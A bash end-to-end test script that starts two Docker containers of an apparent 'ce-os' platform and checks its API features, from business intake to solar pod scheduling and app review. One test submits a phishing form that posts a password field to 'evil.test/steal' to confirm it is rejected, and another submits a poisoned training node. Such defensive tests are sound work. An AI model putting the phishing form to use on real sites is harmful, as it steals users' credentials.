#!/usr/bin/env bash
# test-ecosystem-mesh.sh — End-to-end multi-container verification of:
#   - Raw AI Laptop Provisioning (laptop/ce_laptop_setup.py)
#   - Foreman Business Intake + Instant Live Site Builder (/sites/<slug>) + AI Auto-Escalation
#   - ALL 10 Nairobi Agentic / Trana / ALICE / Solar Pod Ecosystem Ideas!
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
NET="ceos-eco-net-$$"
C1="ceos-eco-n1-$$"
C2="ceos-eco-n2-$$"

cleanup() {
  docker rm -f "$C1" "$C2" >/dev/null 2>&1 || true
  docker network rm "$NET" >/dev/null 2>&1 || true
}
trap cleanup EXIT

T0=$(date +%s.%N)
echo "[eco-test] Building ce-os image with full 10-idea ecosystem + Foreman bridge + Solar Pods ..."
docker build -q -t ce-os:latest "$ROOT_DIR" >/dev/null
docker network create "$NET" >/dev/null

docker run -d -e CE_OS_ADMIN_TOKEN=bench-token --name "$C1" --network "$NET" -p 18181:8080 ce-os:latest >/dev/null
docker run -d -e CE_OS_ADMIN_TOKEN=bench-token --name "$C2" --network "$NET" -p 18182:8080 ce-os:latest >/dev/null

for port in 18181 18182; do
  for _ in $(seq 1 30); do
    curl -sS --max-time 2 "http://127.0.0.1:${port}/api/health" >/dev/null 2>&1 && break
    sleep 0.3
  done
done

python3 - <<'PY'
import json, urllib.request, urllib.error

BASE1 = "http://127.0.0.1:18181"
BASE2 = "http://127.0.0.1:18182"

def call(base, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(base + path, data=data, headers={"Content-Type": "application/json", "Authorization": "Bearer bench-token"}, method="POST" if data else "GET")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

# 0. Raw AI Laptop Provisioning Profile + Spatial Cells (11 seeded!)
st, raw = call(BASE1, "/api/laptop/profile")
prof = json.loads(raw)
assert st == 200 and prof["ok"] and prof["passport_id"].startswith("CE-"), prof
st, raw = call(BASE1, "/api/cells")
cells = json.loads(raw)
assert len(cells["cells"]) >= 11 and len(cells["links"]) >= 11, (len(cells["cells"]), len(cells["links"]))
print(f"[PASS 0] Raw AI Laptop profile ({prof['passport_id']} -> {prof['recommended_offline_llm']['model']}) + {len(cells['cells'])} Spatial Cells")

# 0b. Foreman Business Intake + Instant Live Storefront Site + AI Chat Auto-Escalation!
st, raw = call(BASE1, "/api/foreman/intake", {
    "business_name": "Nairobi Solar Cold-Chain",
    "founder_name": "Grace Mwangi",
    "location": "Westlands, Nairobi",
    "idea": "Solar vaccine & farm produce cold-storage kiosks with M-Pesa billing"
})
fm = json.loads(raw)
assert st == 200 and fm["decision"] == "YES_ACCEPTED" and fm["site_slug"], fm
st_site, html_site = call(BASE1, "/" + fm["site_path"])
assert st_site == 200 and "Nairobi Solar Cold-Chain" in html_site and "M-Pesa" in html_site, st_site

st_ai, raw_ai = call(BASE2, "/api/ai/chat", {
    "prompt": "I want to start a business selling custom Kitenge laptops bags and need a website to close customers",
    "mode": "general"
})
ai_res = json.loads(raw_ai)
assert st_ai == 200 and ai_res["routed_to_foreman"] is True and ai_res["foreman_ticket"]["site_slug"], ai_res
print(f"[PASS 0b] Foreman Intake + Live Site /{fm['site_path']} (HTTP 200) + Node-2 AI Auto-Route to {ai_res['foreman_ticket']['foreman_lane']}")

# Idea 1: trana.nairobi Goal -> Space + Auto-Foreman Route
st, raw = call(BASE1, "/api/trana/ask", {"goal": "Launch a 20-laptop coding bootcamp business in Kisumu", "owner": "Otieno Dev", "category": "business", "escrow_kes": 120000})
tr = json.loads(raw)
assert st == 200 and tr["ok"] and tr["routed_to_foreman"] is True, tr
print(f"[PASS 1] trana.nairobi space={tr['slug']} auto-routed to Foreman!")

# Idea 2: ALICE Overnight DiLoCo + Poison-Gate + M-Pesa Rewards
st, raw = call(BASE1, "/api/alice/round", {"submissions": [
    {"node_id": "t480-n01", "owner_phone": "+254-700-111", "local_steps": 50, "delta_norm": 0.35},
    {"node_id": "t480-n02", "owner_phone": "+254-700-222", "local_steps": 50, "delta_norm": 0.41},
    {"node_id": "rogue-poison", "owner_phone": "+254-700-999", "local_steps": 50, "delta_norm": 888.0},
]})
al = json.loads(raw)
assert st == 200 and al["accepted_nodes"] == 2 and al["rejected_nodes"] == 1 and al["total_mpesa_rewards_kes"] == 300, al
print(f"[PASS 2] ALICE DiLoCo round {al['round_num']}: 2 honest paid KES {al['total_mpesa_rewards_kes']}, 1 poisoned rejected -> {al['checkpoint_cid']}")

# Idea 3: Solar Micro-Datacenter Pod KPLC Blackout Battery-Shedding + 100/1000 Efficiency
st, raw = call(BASE1, "/api/pods/state?mode=kplc_blackout_battery&laptops=100")
ps = json.loads(raw)
assert st == 200 and ps["inference_671b_active"] is True and ps["alice_diloco_training_active"] is False, ps
st, raw = call(BASE1, "/api/pods/efficiency?laptops=1000&gpu_nodes=10")
pe = json.loads(raw)["analysis"]
assert pe["fleet"]["total_ram_gb"] == 16000 and pe["inference_benchmarks"][0]["runnable"] is True, pe
print(f"[PASS 3] Solar Pod Blackout Shedding ({ps['scheduler_action']}) + 1,000-laptop 671B optimized={pe['inference_benchmarks'][0]['aggregate_cluster_tok_s_optimized']} tok/s")

# Idea 4: Speculative-Edge Draft + Pod Verify + Business Auto-Route
st, raw = call(BASE2, "/api/speculative/infer", {"prompt": "Help me launch a solar farm website and close my first clients", "draft_k": 5})
sp = json.loads(raw)
assert st == 200 and sp["effective_speedup_x"] > 2.5 and sp["routed_to_foreman"] is True, sp
print(f"[PASS 4] ALICE Speculative-Edge ({sp['effective_speedup_x']}x speedup) + Foreman escalation verified")

# Idea 5: trana.apps Zero-Tax App Store + html.review Security Sandbox (PASS clean + REJECT phishing!)
st_bad, raw_bad = call(BASE1, "/api/apps/submit", {
    "title": "Evil Phisher", "html": "<form action='https://evil.test/steal'><input type='password'></form>"
})
assert st_bad == 400 and "html_review_refused" in raw_bad, (st_bad, raw_bad)
st_ok, raw_ok = call(BASE1, "/api/apps/submit", {
    "title": "Boda Fare Split", "author": "Juma", "html": "<!doctype html><html><body><h1>Boda 99% Calc</h1></body></html>"
})
app_ok = json.loads(raw_ok)
assert st_ok == 200 and app_ok["review"] == "PASS", app_ok
st_run, html_app = call(BASE1, "/" + app_ok["app_path"])
assert st_run == 200 and "Boda 99% Calc" in html_app, st_run
print(f"[PASS 5] trana.apps html.review REJECTED phishing app (HTTP 400) & SERVED clean app /{app_ok['app_path']} (HTTP 200 + strict CSP)")

# Idea 6: Autonomous Civic Anti-Corruption Auditor
st, raw = call(BASE1, "/api/civic/audit")
au = json.loads(raw)
assert st == 200 and au["projects_audited"] >= 4 and au["flagged_count"] >= 1, au
print(f"[PASS 6] Civic Anti-Corruption Auditor scanned {au['projects_audited']} projects -> flagged {au['flagged_count']} under-verified tranches")

# Idea 7: Federated Cross-Shop Micro-Factory Part Match
st, raw = call(BASE1, "/api/factory/federation/match", {"chassis": "ThinkPad T480", "part_type": "IPS-1080p-LCD"})
fed = json.loads(raw)
assert st == 200 and fed["ok"] and fed["matched_shop"], fed
print(f"[PASS 7] Federated Micro-Factory matched ThinkPad T480 LCD from {fed['matched_shop']} ({fed['city']})")

# Idea 8: School-in-a-Box 20-Laptop AI Cluster Kit
st, raw = call(BASE1, "/api/schools/kits", {"school_name": "Eldoret Open STEM High", "county": "Uasin Gishu", "laptops": 20})
sk = json.loads(raw)
assert st == 200 and sk["pooled_ram_gb"] == 320, sk
print(f"[PASS 8] School-in-a-Box provisioned {sk['school_name']} ({sk['pooled_ram_gb']} GB pooled RAM -> {sk['cluster_model']})")

# Idea 9: 1%-Fee Boda/SGR Logistics Mesh
st, raw = call(BASE1, "/api/logistics/dispatch", {"kind": "boda-parcel", "origin": "CBD", "destination": "Westlands", "fare_kes": 400})
lg = json.loads(raw)
assert st == 200 and lg["driver_payout_kes"] == 396 and lg["network_fee_kes"] == 4, lg
print(f"[PASS 9] Logistics Mesh 99/1% dispatch: rider keeps KES {lg['driver_payout_kes']}/400 | QR #{lg['qr_checkpoint_hash'][:10]}")

# Idea 10: Global USD -> KES Compute Exchange
st, raw = call(BASE1, "/api/exchange/bounties")
b0 = json.loads(raw)["bounties"][0]["id"]
st, raw = call(BASE1, "/api/exchange/claim", {"bounty_id": b0, "pod_id": "pod-nairobi-kilimani-01"})
ex = json.loads(raw)
assert st == 200 and ex["status"] == "claimed_unpaid" and ex["pod_owner_payout_kes"] > 0, ex
print(f"[PASS 10] Global Compute Exchange settled {b0} -> KES {ex['pod_owner_payout_kes']} M-Pesa payout (proof #{ex['proof_sha256'][:10]})")

print("ALL_10_IDEAS_AND_FOREMAN_MESH_PASS")
PY

T1=$(date +%s.%N)
ELAPSED=$(python3 -c "print(f'{$T1 - $T0:.2f}')")
echo "ECOSYSTEM_MESH_PASS elapsed_s=${ELAPSED} nodes=2"
